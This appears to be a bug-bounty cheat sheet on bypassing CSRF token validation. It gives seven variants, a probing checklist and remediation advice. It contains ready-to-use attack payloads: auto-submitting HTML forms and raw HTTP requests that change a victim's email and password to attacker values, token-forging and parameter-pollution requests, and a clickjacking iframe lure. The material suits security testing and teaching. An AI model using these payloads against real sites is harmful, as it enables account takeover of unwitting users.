# CSRF Token Validation Bypass Techniques

**Severity:** P2 for state-changing endpoints (email/password, settings). P3–P4 for low-impact.

## Indicators

- POST with no `csrf_token`
- Token present but any value accepted
- Token validated only when non-empty (absent token bypasses)
- Mutated char still succeeds
- Cross-session token accepted
- Double-submit: match-only, no session check
- Duplicate `csrf_token` params cause inconsistent outcomes
- Missing `X-Frame-Options`/`frame-ancestors`

---

## Variant 1 — No Token

```html
<form id="csrf" action="https://target.example.com/account/settings" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="password" value="NewPassword123">
  <input type="hidden" name="confirm_password" value="NewPassword123">
</form>
<script>document.getElementById('csrf').submit();</script>
```

**Testing:** Remove all CSRF tokens, replay from different origin/session.

---

## Variant 2 — Token Not Validated

```http
POST /users/settings/ HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

ThisAction=AddUser&NextAction=Insert&new_user_email=attacker@evil.com
&csrf_token=ANYTHING_HERE
```

**Testing:** Replace with random string; remove; use another user's token.

---

## Variant 3 — Blacklist (Absent Token Bypasses)

```html
<form method="POST" action="https://target.example.com/api/action" id="csrf">
  <input type="hidden" name="magic_cookie" value="" />
  <input type="hidden" name="param_field" value="payload" />
</form>
<script>document.getElementById("csrf").submit();</script>
```

`magic_cookie=` (empty) bypasses validation that rejects wrong values.

---

## Variant 4 — Weak Token (Not Session-Bound)

Six-step robustness ladder:
1. Remove entirely
2. Empty (`csrf_token=`)
3. Change one char
4. Use different session's token
5. Move body↔URL
6. POST→GET method change

| Test | Vulnerable Result |
|---|---|
| Different account's token | Succeeds |
| Set both header+cookie to `abc123` | **Succeeds — bypass confirmed** |

---

## Variant 5 — Double-Submit Cookie Bypass

```python
if request.header["X-CSRF-Token"] == request.cookie["csrf_token"]:
    # allow request — no session check
```

```http
POST /account/change-password HTTP/1.1
Cookie: csrf_token=arbitrary_value_123
X-CSRF-Token: arbitrary_value_123

new_password=attacker_password&confirm_password=attacker_password
```

**Cookie injection alternatives:** subdomain XSS → `document.cookie`, CRLF injection, related-domain control.

---

## Variant 6 — HTTP Parameter Pollution

```http
POST /users/settings/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

new_user_email=attacker@evil.com&csrf_token=invalid&csrf_token=valid_token
```

WAF checks first; backend validates last — or vice versa.

---

## Variant 7 — Empty/Shared Token + Clickjacking Chain

```http
POST /settings HTTP/1.1
Cookie: session=victim_session

email=attacker@evil.com&csrf_token=
```

Server applies change before validation → email changed despite "Invalid CSRF token" error.

```html
<style>
  iframe { opacity: 0.01; position: absolute; top: 0; left: 0; width: 100%; height: 100%; }
  button { position: absolute; top: 200px; left: 300px; }
</style>
<iframe src="https://target.example.com/settings"></iframe>
<button>Click here to claim your prize!</button>
```

---

## Systematic Endpoint Checklist

| Probe | Vulnerable if... |
|---|---|
| Remove token entirely | 200 / state change applied |
| Empty token | 200 / state change applied |
| Mutate one char | 200 / state change applied |
| Another user's token | 200 / state change applied |
| Duplicate token params (HPP) | 200 / state change applied |
| Arbitrary matching header+cookie | 200 / state change applied |
| POST→GET method change | 200 / state change applied |

## Key Takeaways

- Presence ≠ protection. Any-value-accepted = no protection.
- Blacklist: absent/empty token bypasses check.
- Double-submit match-only: any arbitrary matching pair bypasses.
- HPP exploits backend-specific first/last parameter selection.
- Validate BEFORE acting — never after.
- Developer/API interfaces often weaker protection.
- CORS, subdomain XSS, CRLF elevate double-submit from theoretical to exploitable.

### Remediation

- Synchronizer Token: random per-session, server-side storage, required on all state-changing requests, reject missing/empty/invalid.
- Bind to session, verify server-side — not cookie-vs-header match.
- `SameSite=Strict` or `Lax` as secondary layer.
- `X-Frame-Options: DENY` or `frame-ancestors 'none'`.
